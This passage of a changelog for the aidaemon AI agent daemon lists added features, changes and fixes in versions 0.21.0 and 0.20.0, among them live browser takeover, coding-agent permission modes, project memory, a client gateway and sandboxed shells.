- **Quiet hours do not hold notices for a chat you just wrote in** (in the last 30 minutes).
- **Tool results say what they found.** `search_files` counts matching lines and files apart and searches a single file; `read_file` ignores line ranges on images and binary files; a terminal script reads all of itself before it runs, so a command in it that reads stdin no longer eats the rest.
- **Mandate tasks keep their dependencies,** and one-time backfills no longer rerun at every start.

## [0.21.0] - 2026-11-18

### Added

- **The SDK on crates.io.** The 30 `aidaemon-*` SDK crates are published to crates.io for the first time, at 0.21.0, and the daemon (`cargo install aidaemon`) builds from them.
- **Read aloud.** Under a reply, beside Copy, Read aloud speaks it with the system's own voice: the browser's speech in the web app, `say` on macOS, Windows' built-in voices, and `spd-say` or `espeak-ng` on Linux (no button when a Linux desktop has neither). Code blocks are said as "(code)" and links as their text.
- **Replies stream into the app.** The web and desktop apps show a reply as the model writes it instead of when the turn ends.
- **Steps survive a reconnect.** A client that reconnects during a turn sees what each step was given and gave back, not just its label. Client protocol 1.39.

### Changed

- **Claude keeps its prompt cache.** Deferred tools are declared up front, so loading one no longer rewrites Anthropic's prompt cache: after `load_tools`, calls read about 30k tokens from the cache instead of writing them again. The fixed prefix (tools, system prompt) is cached for an hour, so a reply after a pause or a new conversation within the hour reads it too; the conversation tail keeps the five-minute cache.
- **Faster turn setup.** The relationship router runs beside the turn digest instead of after it (setup about 2.7 s to 1.8 s on Claude).
- The app uses nsh 0.6.0 from crates.io instead of a fork; 0.6.0 includes every fix the fork carried.

### Fixed

- **Claude through the catalog's Anthropic URL.** A base URL ending in `/v1` (the catalog's form) posted to `/v1/v1/messages` and got a 404 on every call.
- **Gemini tool calls.** Tool results go back as user-role parts, because current Gemini models refuse the `function` role. Before, a turn with a tool call fell back again and again (an image tool ran ten times or more) and never replied.
- **Turn planning on Claude.** The relationship router and the request compiler asked for an open object schema, which Claude could only answer with `{}`, so both answers were dropped.
- **A delivered image ends the turn.** A generated image now satisfies a planned file write, so closeout no longer held a delivered reply for five more model calls and recorded the run as partial.
- **No needless closing call.** `track_requirements` marks items its tool calls already proved, so the model no longer spends a call ticking them off.
- **Stories and other replies that are the result.** A request to write something in the conversation (a story) is no longer sent back for unmade changes, and a closeout pass that changes nothing keeps the answer it interrupted. A held stop tells the model its reply was not delivered.
- **Dictation in the Mac app.** The downloaded app explains its microphone and speech recognition use and its signature allows audio input, so dictation is offered there; before, the packaged app could not dictate.
- **Dictation stops at Send.** Sending a message ends dictation, so speech no longer keeps writing into the composer.

## [0.20.0] - 2026-11-18

### Added

- **Watch and take over the agent's browser.** A conversation's header opens a live view of the agent's browser: watch it work, take control, and give it back. On a phone it works like a browser: tap to click, drag to scroll, pinch to zoom, and type straight into the page with the phone's own keyboard, held upright or sideways; with a mouse and keyboard it works like a remote desktop window. When the agent needs you (a sign-in, a captcha), `hand_over` sends a take-over card on every channel (Open the live view, Done, Not now; one at a time per site, 30 minutes) and a link that opens the view. A tap with Point tells the agent what is at that spot, never a field's value. Sign-ins are kept on the agent's own browser profile until you forget them. Client protocol 1.30–1.34.
- **Screens as live views.** `[surfaces] desktop` (off by default, macOS) shows this computer's displays the same way, and `aidaemon share-screen` pairs another computer once and shares its main display; the agent's desktop actions wait while you drive, and the computer says it is being controlled.
- **Coding agents in a permission mode you choose.** Each coding agent runs in one of three modes, set per agent in Settings: checked by AIdaemon (the default: confined to the project folder, and anything beyond it asked and judged by your own rules), every command checked, or full access (which asks before it is set). Claude Code and Codex ask AIdaemon instead of refusing on their own, so your grants answer what they cover and a card asks the rest. Agents that speak the Agent Client Protocol are hosted over it: Antigravity CLI and Gemini CLI are built in, any other with `protocol = "acp"`. Settings shows whether each agent can work now (Ready, or Not usable with its reason and fix, and Check again), and work is never routed to one that cannot. SDK: the `aidaemon-coding-agents` crate (`aidaemon-sdk` feature `coding-agents`). Client protocol 1.36 and 1.38.
- **A project's files in the app.** A coding conversation's details pane has a Files tab, and a project's page opens its folder: read-only, one folder at a time, git's changes marked, ignored files on request, secrets shown by name only. Pictures and PDFs preview (pictures zoom in place), and a file can go full screen. Client protocol 1.32.
- **Models stay current.** Once a day the daemon checks each provider's model list and moves a model to the newest version of its own line (`gpt-6-sol` to `gpt-6.2-sol`, never another size, a snapshot or a preview). It first proves the new model with one tool call, keeps the old one as the first fallback, and tells you in your chat or the app. Pay-per-token providers are only told. `provider.auto_upgrade = false` turns it off, and a `/model` pin postpones it.
- **See which model wrote a reply.** Under a reply in the app, after its time and Copy, the provider's mark and name and the model that wrote it ("ChatGPT · gpt-6.2-sol"). It is the model that actually answered: when a failover answered for the chosen model, the reply names the failover, and the reply is recorded under that model. Older replies show it too when their model is one a connected provider still lists. Client protocol 1.35: `served_by` (`preset`, `provider`, `model`) on `turn_completed` and history messages; `ClientHost::served_by`.
- **What each account has used and has left.** Settings shows a ChatGPT plan's 5-hour and weekly limits and an OpenRouter key's balance, each with a meter and its reset. Client protocol 1.37.
- **Schedules in any time zone.** A time or a recurring schedule may name an IANA zone ("every weekday at 8am Europe/Madrid", "2030-07-15 09:00 Asia/Tokyo"), and it follows that zone's daylight saving. Automation cards show the schedule's zone and the runs in your time.
- **Edit and resend a message.** Every message you sent has Copy, Edit and Send again under it. Edit puts its text and files back in the composer; both add a new message at the end, so nothing above is lost.
- **Pull to refresh.** In the app, pull a list down past its top (the conversations, a conversation, Changes, Automations, Memory, System, Settings) to read everything again; on desktop, Cmd/Ctrl+R or the palette's Refresh. Back after 30 seconds or more away, the app reads everything again on its own, and the open conversation catches up on what it missed without showing anything twice.
- **Archive conversations.** Archive or bring back a conversation from its menu. The archived are listed under Archived in the sidebar's filter and on each project's page, and a search looks through them too. Writing in an archived chat brings it back.
- **Dictation in the web app**, through the browser's speech recognizer.
- **Interrupted work finishes after a restart.** A chat whose last turn was cut off by a restart gets one continuation at startup, which uses the work already done and re-runs nothing whose effect is unknown.
- **Settings ask in place.** A setting that needs a restart offers Restart now when it is saved, and a bar under Settings keeps offering it. A change the daemon needs you to approve is asked right on the Settings page. Switching the main provider keeps the old one as a failover with its key.
- **An ARM64 Linux download** (daemon and app), which Homebrew on ARM Linux installs.
- **A Windows download.** Releases carry `aidaemon-windows-x86_64.zip`: `aidaemon.exe` and `aidaemon-app.exe` side by side. Extract it and open the app; **Run it here** starts the daemon at logon.
- **Missed runs are in an automation's history.** When the daemon was off and a recurring automation's run is past its catch-up window, the skipped run is now recorded (dated when it was due, "The daemon wasn't running when this was due.") besides the notice, so the app's last-run line reads "Last run due … · Missed" and its recent runs list it as Missed. A miss is not a failure: it never counts toward the failures that pause an automation (client protocol 1.28: run outcome `missed`; older clients read it as unknown).
- **Pin, sort and delete projects in the app.** A project's menu (right click, long press) pins it to the top of the sidebar, so Home always shows it, moves it up or down, and deletes it after asking. In All projects each row has a handle that drags it into place. Pins and order are kept on each device, like conversation pins. Deleting a project moves its conversations, goals and runs to no project and unlinks its chat bots. Its folder on disk is left alone. Client protocol 1.27: `delete_project` and `project_deleted`.
- **Project memory.** A conversation placed in a project (the app's Code conversations, a chat moved there with `/project`, a sub-agent working for one, a task worktree cut from its repository) keeps what it learns about the project in that project's own notes instead of your personal memory: Markdown files with a generated `MEMORY.md` index under `~/.aidaemon/projects/<project-id>/memory/`, outside the repository and keyed by the project's id so a rename or a moved folder keeps them. `remember_fact` takes `scope: "project" | "personal"` (default `project` in a project conversation). Background extraction, consolidation and delegated-task learning route the same way. Facts about you and the people around you always stay personal, a preference stays personal unless it is said to be the project's, and a project note can never replace, merge with or crowd out a personal fact. A project turn shows the project's index after your own memory, and so do `cli_agent` runs given a `system_instruction`. Past-conversation summaries (episodes) follow the same line: one from a project's conversation is recalled only in that project, and plain chats recall only their own (`RecallSource::with_session_projects`, `aidaemon_memory::project::SessionProjects`). Guests, shared groups, public channels and mandate runs keep today's memory. `/memory` shows where a chat's project memory lives and what it holds. `[memory] project_memory = false` turns it off and `[memory] projects_dir` moves it. SDK: `aidaemon_core::ProjectRef`, `MemoryTurn::project`, `ToolCallContext::project` and `aidaemon_memory::project` (`ProjectNotes`, routing); `FullMemory`, `ScopedMemory`, `RecallSource`, `FactConsolidator` and `MemoryJobs` take project notes with `with_project_notes`.
- **Project skills and project MCP servers.** In a project conversation the agent also lists and loads the skills the repository keeps in `.agents/skills/<name>/SKILL.md` and `.claude/skills/<name>/SKILL.md` (your own skills win a name clash; a skill linked from outside the repository is skipped; a repository skill is shown as the repository's guidance and authorizes nothing). `manage_mcp` gains `project_list`, `project_start` and `project_stop` for the servers the project's `.mcp.json` declares: a server starts only after you approve its exact command, args and environment for that project, `${VAR}` references are never expanded from this computer, it is not saved and lasts until the daemon restarts, and its tools are offered only in that project's conversations.
- **Your own instructions for every project.** `~/.aidaemon/AGENTS.md` is loaded as the broadest instruction file of every project the agent works in, like `~/.codex/AGENTS.md` and `~/.claude/CLAUDE.md`: the project's own files come after it and win, and it is the first cut when the instruction budget is reached. In a bound workspace, `/init` (or asking to set up its agent instructions) drafts a short `AGENTS.md`, or proposes edits to the one that is there.
- **First run from the app.** With no config the daemon runs setup mode: the Client Gateway on its usual loopback address with no agent behind it, the app's local token minted, and a one-time link and code printed for a device elsewhere (the first device to redeem it becomes the owner device; a client signing in with the local token ends it). The app asks where the agent runs (here: `aidaemon service install`; elsewhere: paste the printed link), then the one step that must pass, a model: models already on the machine (a ChatGPT sign-in, `OPENAI_API_KEY` and the like) are found and tried, a ChatGPT sign-in runs from the app (on another device, paste the address the browser ends on), and a provider key is checked first, then you pick a model from the account's own list (the usual one preselected when the account has it), and one test call must answer before anything is saved; each provider says whether it uses your plan or bills per token. Providers, their starting models and their key variables come from one table in the SDK (`aidaemon_providers::catalog`), which `manage_config` and the SDK's `provider_from_env` read too: Anthropic now starts on `claude-sonnet-5-5` and the ChatGPT subscription on `gpt-6-sol` instead of the older models the presets named. The config is written through `manage_config`'s `switch_provider` and the daemon starts with it in the same process. Then an optional chat step (a Telegram, Slack or Discord bot connected by its token, done once your first message there has been answered) and a first conversation whose greeting says what the agent does on its own, what it asks about first, and offers prompts to press. `aidaemon setup` takes the model step in a terminal. Client protocol 1.5: `get_setup`, `setup`, `setup_updated`, `welcome.setup`, `assistant_message.suggestions`, `feature_requested`.
- **A macOS download.** Releases carry `AIdaemon-macos-aarch64.dmg` and `AIdaemon-macos-x86_64.dmg`: `AIdaemon.app` with the daemon inside it as a helper app (bundle id `ai.aidaemon`), signed with a Developer ID and notarized when the release has the signing secrets. Drag it to Applications, open it, press Run it here: no terminal. The daemon then runs at login from inside the app, and updates with it (its self-updater leaves a signed app alone and says to get the new download). The `macOS app (test build)` workflow builds the same on demand.
- `aidaemon service install` runs the daemon for this user at login and starts it now, with no administrator rights (launchd agent, systemd user unit, Windows logon task); `aidaemon service uninstall` removes it.
- The agent can ask you to turn on a feature that is off when a task needs it (`request_feature`: browsing, voice notes, computer use). The app shows a card that turns it on (on macOS it then opens the privacy settings for computer use); nothing changes until you press it.
- The first approval card on each device says what the agent asks about and what each answer does.
- **Settings in the AIdaemon app.** A Settings page (desktop, web and terminal) shows every setting `config.toml` holds or `config.toml.example` documents, by table, with its value or default, whether changing it asks first, and whether it takes effect on a reload or a restart. Edit any of them in place, or any other key by path; store secrets (shown only as stored, never sent back) in the keychain; switch providers and add or remove failovers; remove runtime bots; enable, disable, restart or remove MCP servers; Reload or Restart. Changes go through `manage_config`'s own checks, backups and refusals. Security-sensitive ones (secrets, `base_url`, allowed users, the gateway, exposure, MCP and CLI agent commands, execution, the terminal's permission mode) wait for an approval like any card, and widening `[authority]` may only be approved from another device or the owner's local token. A change to the gateway's address or its exposure rolls back unless an app reconnects within two minutes of the restart. The database can be moved and its key rotated at the next restart, before it opens, with a backup kept until the result checks out. Client protocol 1.4: `get_settings`, `change_settings`, `settings_updated`.
- The agent can move your app's view. Ask in the AIdaemon app (terminal or web) ("show me what's waiting", "open the plan session") and it opens the session, brings the approval card up, shows the running work or focuses a pane, with a one-line note of what moved and why and a way back. Only the app you typed in moves; a move never answers an approval, sends, pairs or stops anything, and while you are typing it is only offered. New tool `client_view`, offered only on a turn sent from an app that can show it (on with `[client_gateway]`; turn off with the tool switch `client_view`).
- The AIdaemon app is keyboard-first: Esc stops the session's work, `y`/`s`/`a`/`n` answer the card once it has been on screen long enough to read, one palette (Ctrl/Cmd+K) for sessions and commands, and a status line that always says whether the daemon is connected, reconnecting, not running or has signed the device out.
- **The AIdaemon app (`clients/app`): one client for the desktop, the web and the terminal.** Chat, every chat's turns and approvals, and the agent's running work, built on Native Shell. `aidaemon app` opens it in a window, `aidaemon tui` in this terminal (both need `[client_gateway] enabled` and the `aidaemon-app` binary, which ships with releases and install.sh); `aidaemon web` opens its web build in this machine's browser and pairs it (confirm in the terminal). The gateway serves the web build (installed to `~/.aidaemon/app-web`) at `/client/v1/next/`, and `/client/v1/app` redirects there. The apps sign in with the local token saved at `~/.aidaemon/client-token` (owner-only), minted on first use; `aidaemon client-token` now saves it there instead of printing it (`--print` for scripts). With the gateway off they say how to turn it on. Ask the agent to "enable the client gateway" and `manage_config` does it in one approved step: `[client_gateway] enabled = true` plus the saved token, never shown in chat, then `/restart`. Any change to a `client_gateway` key now needs the owner's approval. Releases ship `aidaemon-app` and `aidaemon-app-web.tar.gz`.
- **Pair phones and browsers with the Client Gateway.** `/pair_device` in a chat (or `aidaemon pair` at the terminal, which shows a QR code) makes a single-use code valid ten minutes; the device redeems it with its own P-256 key and you confirm in that chat (or terminal). Each connection signs a challenge for a 15-minute token carrying the device's scopes (observe, chat, approve) and, for a watch, a risk ceiling. `/devices` lists them; `/revoke_device <id>` ends a device's tokens and open connections at once. Set `public_url` to your HTTPS tunnel so pairing links point there.
- **Client Gateway (off by default).** `[client_gateway] enabled = true` serves the AIdaemon Client Protocol v1 on a loopback port (WebSocket `/client/v1/ws`, plus `POST /client/v1/commands` and the long-poll `GET /client/v1/events`) for the owner's own apps. An app's message runs on the same turn runner as the chat bots; every chat's turns show as client events; every approval card can be answered from the app, first answer wins (the chat's card then says who answered); clients resume from their last event without loss or duplicates, or get a snapshot. `aidaemon client-token` mints the local token. A non-loopback bind is refused.
- **The SDK's shell is sandboxed by default on Linux too.** `aidaemon_tools::default_tools` (and `Shell::sandboxed`) run commands in bubblewrap on Linux, as they use seatbelt on macOS: the workspace is writable, the rest of the filesystem read-only, `/tmp` private, the network off unless allowed. Without a working `bwrap` the shell runs on the host and logs a one-time warning instead of pretending. Override with `default_tools_with_sandbox` or `AIDAEMON_SHELL_SANDBOX=auto|bubblewrap|seatbelt|local`; `Shell::deny_read` hides host paths from the contained backends. The bubblewrap backend's confinement tests now run for real on Linux CI. The daemon's `terminal` tool is unchanged (`[terminal] confinement = "host"` by default on every platform).
- **A snapshot of the database before each upgrade.** The first time a new aidaemon version starts on an existing database, it writes a consistent, compacted copy (`VACUUM INTO`, encrypted with the same key) to `backups/` next to the database before any migration runs, and keeps the newest two (`[state] upgrade_backups`, `0` turns it off). Upgrading still needs no manual step: every schema change in this release is applied by the startup migrations.
- **SQLite upkeep.** The query planner's statistics are refreshed after startup migrations and every six hours (`PRAGMA optimize`, bounded per index); a database that was never analyzed gets them on its first start. SDK users get the same through `aidaemon_store_sqlite::maintenance::{optimize, snapshot}`, and `SqliteStore::open` now applies the daemon's cache, mmap and temp-store settings and optimizes at open.
- **Used-up quotas fall over to other providers at once.** A ChatGPT plan's usage limit, a Gemini daily quota, an account out of credit (OpenAI `insufficient_quota`, Anthropic "credit balance is too low") or a rejected key now skips that account's other models without sending them and moves to the next `[[provider.fallbacks]]` entry, instead of retrying each model with backoff (about 90 seconds on a capped ChatGPT plan). The account stays skipped by every caller until the quota's stated reset (a few minutes when none is stated). When every provider fails, the reply names the limit and when it resets instead of the last fallback's error.
- **Swappable long-term memory.** Agent turns reach memory only through a memory plugin: recall is injected by a `before_model` hook, extraction and learning run at run end, and the plugin owns its tools. `[memory] backend = "sdk"` (with the `sdk-memory` cargo feature) uses the `aidaemon-memory` crate instead of the daemon's own memory (`remember` / `recall` tools, a separate SQLite file at `[memory] path`). Default `daemon`. Background memory jobs (consolidation, retention, people intelligence, `/memory`) still use the daemon store.

### Changed

- **Decisions come from typed state, not wording.** The daemon no longer reads meaning into the words of your messages, model replies or tool output when it decides what to do. What you will notice: a schedule's time is read exactly or refused ("in 2 months" is no longer 2 minutes; "EST" asks for the zone's IANA name). A goal that starts with "remind me" is done by the agent, not sent back as text. A goal or task runs as written instead of sleeping on "in 5 minutes". A goal is picked only by its id or its exact objective. A remembered fact replaces only the fact with the same key (an allergy no longer replaces a favorite drink). Birthdays and important dates are stored as ISO dates, and old ones are converted. A tool that runs out of time can be retried instead of counting against it.
- **A turn that fails over stays on the model that took over** for the rest of that turn, and a fallback model no longer receives the failed model's encrypted reasoning. A sub-agent keeps the model it was started with.
- **A one-off task you scheduled for a time delivers then**, quiet hours or not, like a reminder; recurring work still waits for the morning.
- **The agent's browser closes after 5 idle minutes**, and its page fills the window.
- **`manage_config` asks only for a change it would write**, and changing a provider's main model through the agent asks you first.
- **Gemini CLI is no longer looked for on its own**, since Google stopped personal sign-ins; one you add is still recognized. Antigravity CLI takes its place in the default order.
- **Slack answers in a channel only when tagged.** An owner's untagged channel message used to run the agent like anyone's DM; now a channel or group message is answered only when it @mentions the bot, for owners too. An owner's untagged reply still continues a thread the bot is already answering in, and a typed `!command` still works. DMs are unchanged.
- With no usable keychain (a headless server with no secret service), secrets are kept in the owner-only `.env` beside the database key instead of failing, and setup says so.
- Widening `[authority]` from an app asks another device only when one exists (another paired device, or a chat); a lone device confirms it on a card that says so.
- The terminal setup wizard is gone: `aidaemon` with no config runs setup mode, and `aidaemon setup` the model step in a terminal. `aidaemon setup low-latency` is unchanged.
- The local embedding model is configurable: `[memory] embedding_model` takes any fastembed text model by name (`AllMiniLML6V2Q`, `BGESmallENV15`, `BGEBaseENV15`, `ParaphraseMLMiniLML12V2`, ...; an unknown name fails at startup with the supported list). The default is now the quantized AllMiniLM-L6-v2 (`AllMiniLML6V2Q`), about a quarter of the full model's download and memory with nearly the same vectors. When the configured model differs from the one the stored vectors came from, the daemon drops the old vectors and re-embeds facts, episodes, procedures and error solutions in the background, so startup is not held up; recall is lexical until it finishes. The first start after upgrading does this once. Vectors are read at the model's own dimension, so 768- and 1024-dimension models work. The `sdk` memory backend uses the same setting and re-embeds its store the same way. The previous model (`models--Qdrant--all-MiniLM-L6-v2-onnx` in `.fastembed_cache`) can be deleted unless you set `embedding_model = "AllMiniLML6V2"`. SDK: `FastEmbedder::named` and `FastEmbedder::supported` pick a model (`FastEmbedder::new` is still AllMiniLM-L6-v2), `FastEmbedder::MODEL_ID` is replaced by `Embedder::model_id`, `embeddings::EmbeddingService::fastembed_named` and `DAEMON_EMBEDDING_MODEL` are new, `SqliteMemory::forget_other_models_vectors` drops another model's vectors, and the deterministic test embedder reports its own model id instead of AllMiniLM-L6-v2's.
- Memory search no longer uses the cross-encoder reranker (jina-reranker-v2-base-multilingual), a 1.1 GB download that was loaded into RAM on the first `manage_memories` search. Measured on the memory search fixture with the real embedder, it found the right fact less often (18 of 22 questions vs 21 of 22 without it): its relevance floor dropped answers like "who am I married to" and "where do I live". It also made a typical search take about 200 ms instead of 8 ms. Explicit search now ranks keyword and embedding matches by reciprocal rank fusion, as it already did whenever the reranker was unavailable. Per-turn recall never used the reranker and is unchanged. Embeddings are unchanged, so stored vectors stay valid. The downloaded model can be deleted: `models--jinaai--jina-reranker-v2-base-multilingual` in the daemon's `.fastembed_cache` directory. SDK: `aidaemon_memory::sqlite::Reranker`, `SqliteMemory::with_reranker`, `DEFAULT_RERANK_DEADLINE`, `search::RelevanceFloor` and `FactSearchReport`'s `passed_floor`, `reranked`, `floor_applied` and `best_score` are removed, and `search::rank` and `search::rank_related` no longer take rerank scores or a floor.
- A long task no longer loses track of what it read when the model's context window fills. Each model request is now fitted by one budgeter: old tool results are replaced by a short note saying which call returned what (first and last line, size), and the model is told plainly when a result it has not seen yet was left out, so it asks for it again instead of guessing. Before, the oldest steps were dropped without a word (the model restarted the task) and a turn with many large results could still go over the window and fail. The budget follows the model's real token count as replies report it, and a provider saying a request was too long lowers the budget even for a model with a configured `model_budgets` entry.
- The release binary includes the Docker execution backend: `execution-docker` is a default feature (it adds no dependencies), so `[execution] backend = "docker"` works without a custom build. Docker is still needed only when that backend is selected.
- On Linux, `[terminal] confinement = "sandbox"` no longer fails when the Codex sandbox adapter is not installed: it confines commands with bubblewrap (`bwrap`) instead, with the same task-scoped read, write and network grants, and logs which sandbox it uses. With neither available the command is refused, never run on the host. `host` stays the default on every OS.
- **Fewer dependencies.** Unused direct dependencies are gone (globset, htmd, ignore, llm_readability, sha1, zeroize), and once_cell, fd-lock and async-std are replaced by std and tokio equivalents: the single-instance lock uses std's file lock, the email trigger runs on the daemon's tokio runtime, and the Slack/Discord channels and terminal bridge share chromiumoxide's WebSocket stack. About 17 fewer third-party crates in the default build.
- **Explicit memory search ranks one list.** `manage_memories` `search` now pools keyword and semantic candidates and orders them by reciprocal rank fusion. Keyword matches are weighted by how rare each word is, and exact-key matches always come first. Multi-word phrase matches pin a fact only on whole consecutive words, at most five per search. "Related context" lists at most five facts, drawn only from the namespaces, people and family facts of the results actually shown, and ranked against the query. Owner facts shown through their canonical projection remain semantically searchable. The header reports how many facts were shown and considered. SDK stores get this through `FactStore::search_facts` and `aidaemon_memory::search`; `search_facts_semantic` and `assemble_neighborhood` are removed.
- **A tool must now explicitly signal that it has finished.** A phrase like "Moved to background" in its output no longer ends a run.
- **A request that fails on the provider is queued again.** Since every turn moved to the SDK kernel, a turn that failed on the model provider before any tool ran was no longer queued for an automatic re-run. It is again, for a person's own request (not goal runs, sub-agents or automated triggers). After a plan's usage limit, the re-run waits until just after the stated reset, as long as that is within 12 hours, and the reply says when.
- **A rejected key moves on to the fallback providers.** Authentication failures used to end the call; other configured providers are now tried.
- **Recalled memory is its own system message.** Facts, episodes, the core profile and the critical-facts block moved out of the system prompt into one note placed after the per-task context, so the core prompt stays byte-stable across turns.
- **`[state] daily_token_budget` is ignored** (logged once at startup). The SDK kernel never enforced it; per-goal daily budgets and `subagents.task_token_budget` still apply. Cap total spend with a provider spend limit.
- **A scheduled run's per-check budget is its only token limit.** When a scheduled goal sets `budget_per_check`, `subagents.task_token_budget` no longer stacks on top of it, so the run budget's extension and alert decide when it stops. Without a per-check budget the task budget applies as before.
- **The legacy loop's code is deleted** (about 37,000 lines): its phases, gates, forcing ladder, recovery builders and the tests that only exercised them. The replay-note learning channel, which only the dropped gates fed, is gone with them.
- **Every agent turn runs on the aidaemon SDK kernel.** The legacy iteration loop is gone; turn setup (assessment, contract, prompt, tool filtering) is unchanged and the kernel drives model calls, tool dispatch and the ledger closeout. The `sdk-engine` cargo feature is removed, and `[agent.engine] kind` is accepted but ignored (logged once). Not carried over: the intent gate, pre-execution plan / critique / evidence gates, the reflection side call, the semantic read cache and guided `tool_choice` forcing.
- **Plain reminders skip the agent.** `create_scheduled_goal` takes a typed `reminder` message; such a goal is active at once (no confirmation prompt, since it only messages you) and fires as "⏰ Reminder: …" instead of running a task lead and an executor.
- **`set_reminder` tool.** A plain reminder takes two required fields, `message` and `when`, instead of an action inside the 24-action `manage_memories` (where cheaper models picked the wrong action or dropped the schedule).
- **Browser navigation shows the page.** `navigate` and `new_tab` return a short text preview, so the agent no longer needs a `get_text` or a screenshot (which was also posted to the chat) after every page it opens.
- **Edit backups leave your folders alone.** `write_file`/`edit_file` keep their one-per-file backup under `~/.aidaemon/file-backups/` on the local backend instead of writing `<file>.bak` beside it.

### Dependencies updated

- Every dependency moved to its latest semver-compatible release, and to its latest major: reqwest 0.13 (one HTTP client in the tree, rustls), sqlx 0.9 with libsqlite3-sys 0.37 (SQLCipher builds unchanged), rand 0.10 with the RustCrypto 0.11 generation (sha2, hmac, hkdf, aes-gcm, p256 0.14), tokio-tungstenite 0.30, toml 1.2 and toml_edit 0.25, self_update 1.3, sysinfo 0.40, dirs 7, croner 4, strum 0.28, dialoguer 0.12, base64 0.23, htmd 0.5, portable-pty 0.9, fastembed 7 (same AllMiniLM-L6-v2 model, so stored embeddings stay valid), chromiumoxide 0.9, keyring 4 (finds secrets saved by keyring 3), async-imap 0.12 and others. serde_yaml (deprecated) is replaced by serde-saphyr, read with YAML 1.2 scalars so config and scenario files parse as before. Digests, keys and signatures are byte-for-byte the same. Built and linted on Rust 1.99.
- Intel Macs: the local embedding model now runs on ONNX Runtime 1.31.0 from the sherpa-onnx project's static build (`scripts/onnxruntime-intel-mac.sh`, pinned by SHA-256), since Microsoft publishes no Intel Mac build from 1.24, the version fastembed 7 needs.

### Fixed

- Newer ChatGPT models refused every request with HTTP 400 over a tool schema, so each call fell back to the previous model.
- Notices about updates, model upgrades and triggers reach your Telegram chat; they were queued and never delivered.
- A message the running turn reads mid-turn shows in the app and gets a real answer.
- A stop's report shows in the conversation that was stopped, and a second tap on Send no longer stops the work it just joined.
- Dictation no longer brings back a message that was already sent.
- In the web app, a delegated run's output no longer stopped the whole app until a reload.
- An automation's card no longer shows a last run for a run that has not started.
- The agent's browser kept no sign-ins and ignored its window size, because its flags reached Chrome in the wrong form.
- A device that has just been paired can sign in right away: the device is saved before the pairing reads approved, so a quick sign-in is no longer refused.
- **Pictures and files the agent sends stay in the conversation.** The app showed a screenshot or document the agent sent only until the page reloaded: the transcript kept a text note for documents and nothing for pictures. Now the delivery note carries the file (the copy the app keeps) and the caption the owner saw, so a reload, another device or a later visit shows it again; the note's text stays for the model and the turn's tools stay with its reply. SDK: `AssistantNoteSink::record_delivered_files`, `MediaTap::delivered` returns the kept copy, `AssistantResponseData::attachments`, `MessageAnnotation::DeliveredFiles`.
- **Background fact extraction stores only what the user stated.** Each extracted fact must carry the user's stance and a verbatim quote from the user's message; a question ("do you know what kind of boat I own?") no longer becomes a stored fact, and facts the agent already saved during the turn are not stored a second time under another key.

- **Saving a fact into a large category is fast again.** The key-similarity check embedded every stored key in the category on each write, about 9 seconds with 1,500 project facts. Each stored key's vector is now computed once and kept with the fact (removed with it by retention), so later writes embed only the new key. Each write also re-projected every fact in its category, superseded rows included, into the claim index; it now projects only the rows that write changed.

- **"Database is locked" when tagging the identity of a user message.** The annotation takes the write lock before reading, so a concurrent commit no longer fails it instantly.

- **"Database is locked" under concurrent writes.** 38 write transactions began deferred; under WAL one that reads before it writes fails at once when another connection commits first, and the busy timeout cannot help. Every write transaction now takes the write lock when it begins (`BEGIN IMMEDIATE`), and a test rejects a new deferred one. In a contention benchmark with eight writers, deferred transactions lost 85% of their commits and immediate ones none.

- **Faster memory recall.** Fact recall over 4,000 facts went from 178 ms to 39 ms (p95 241 ms to 43 ms): decoded embedding vectors stay in memory until the table changes (tracked by a trigger-maintained counter, so writes from anywhere invalidate them), the per-hit lookups that ran one query per fact are batched, and recall no longer loads every fact's embedding blob. The counter and triggers are created by the startup migration.

- **SDK turns keep the legacy tool boundary.** Behavior the old dispatcher owned is back on every turn:
  - Untrusted tool output (web, MCP, terminal, channel history) is wrapped as data and sanitized again before the model sees it, and an oversized result is paged, spilled to a file, or compressed to the per-model cap.
  - A call without a directory runs in the request's project directory (a scheduled goal's bound workspace), not the daemon's cwd.
  - The controller refuses protected host data and undeclared writes outside the task boundary, and an exact out-of-scope terminal target goes to the approval prompt.
  - Tools run under the configured call timeout.
  - A tool that returns an error, and a call the kernel refuses itself (unknown tool, invalid arguments, the same-tool limit), now leave a typed receipt in the run ledger.
  - A `computer_use` loop's pinned vision model serves the rest of its task, and a GUI success claim waits for a look after an unverified coordinate click.
- **Task outcomes follow receipts.** A run with no contract whose operations all failed is recorded as failed, and a run that owed work but ran nothing is failed rather than partial. Before, both could read as succeeded or partial.
- **Budget pressure is visible again.** A task or scheduled run gets one warning at 80% of its token budget before it is stopped.
- **Finished checklists don't come back.** Advisory checklist steps are closed when the run completes, so a restart no longer pauses the plan and asks to resume finished work.
- **Mandate reviews end on their decision.** A committed WAIT, ASK or STOP ends the review without another model call, and an exhausted cycle balance closes from that decision (or a bounded WAIT) instead of failing as a provider error.
- **Stopped runs reply in plain language.** A run that hits a limit, gets stuck or loses the provider no longer shows internal debug text; its reply is sanitized, provider errors are redacted, and secrets are filtered on public channels.
- **Learning sees failures again.** Tool errors and the recoveries that follow feed error solutions and failure patterns; failed model calls are recorded in telemetry; token estimates are calibrated; a provider blip before any work gets the longer retry ladder; and a reply cut off while thinking lowers reasoning effort for the next call.
- **`web_fetch` keeps listing pages whole.** On download and release pages readability kept a side section (python.org: "verify your download") and dropped the release list, so the agent reported an older version as current. A short extract cut from a large page now returns the whole page text.
- **A silent model no longer replaces a real answer with "I completed N actions."** When the closeout sends a correct final answer back for more work and the model then replies with nothing, that answer ships instead of a generic activity summary.
- **Folder-scoped checklist steps close.** A write or read inside a folder the checklist named now counts for that folder.
- **Cancelling a goal's last schedule cancels the goal**, and `list_scheduled` shows active goals that have no schedule (they never run) so they can be cancelled.
- **Read-only requests can use the terminal again.** The authority check judged `terminal` as a whole (not read-only) and refused even a plain `find`; it now judges each call, and the terminal still enforces read-only itself.
- **Recall of earlier work works with models that fill every field.** Optional tool arguments left as `""` or `[]` are dropped before dispatch, so `search_history` no longer filters on an empty session and `create_scheduled_goal` no longer loses `schedule` behind an empty `schedules`.
- **An inspection step is not reopened by the edit built on it.** A checklist observation that a later item depends on is no longer invalidated by that item's changes, so "inspect → edit → verify" turns stop looping on an impossible pre-edit inspection.
- **Background jobs hand off in plain language**, and a small text result file is quoted in its delivery caption.
- **Scheduled-run cards show the outcome**, not the "Goal completed:" label.
- **`/model` leads the task assessment** as well as the turn.
- **Telegram:** inline code inside bold, italic or link text no longer shows literal backticks.

### Security

- `install.sh` installs nothing it cannot verify.
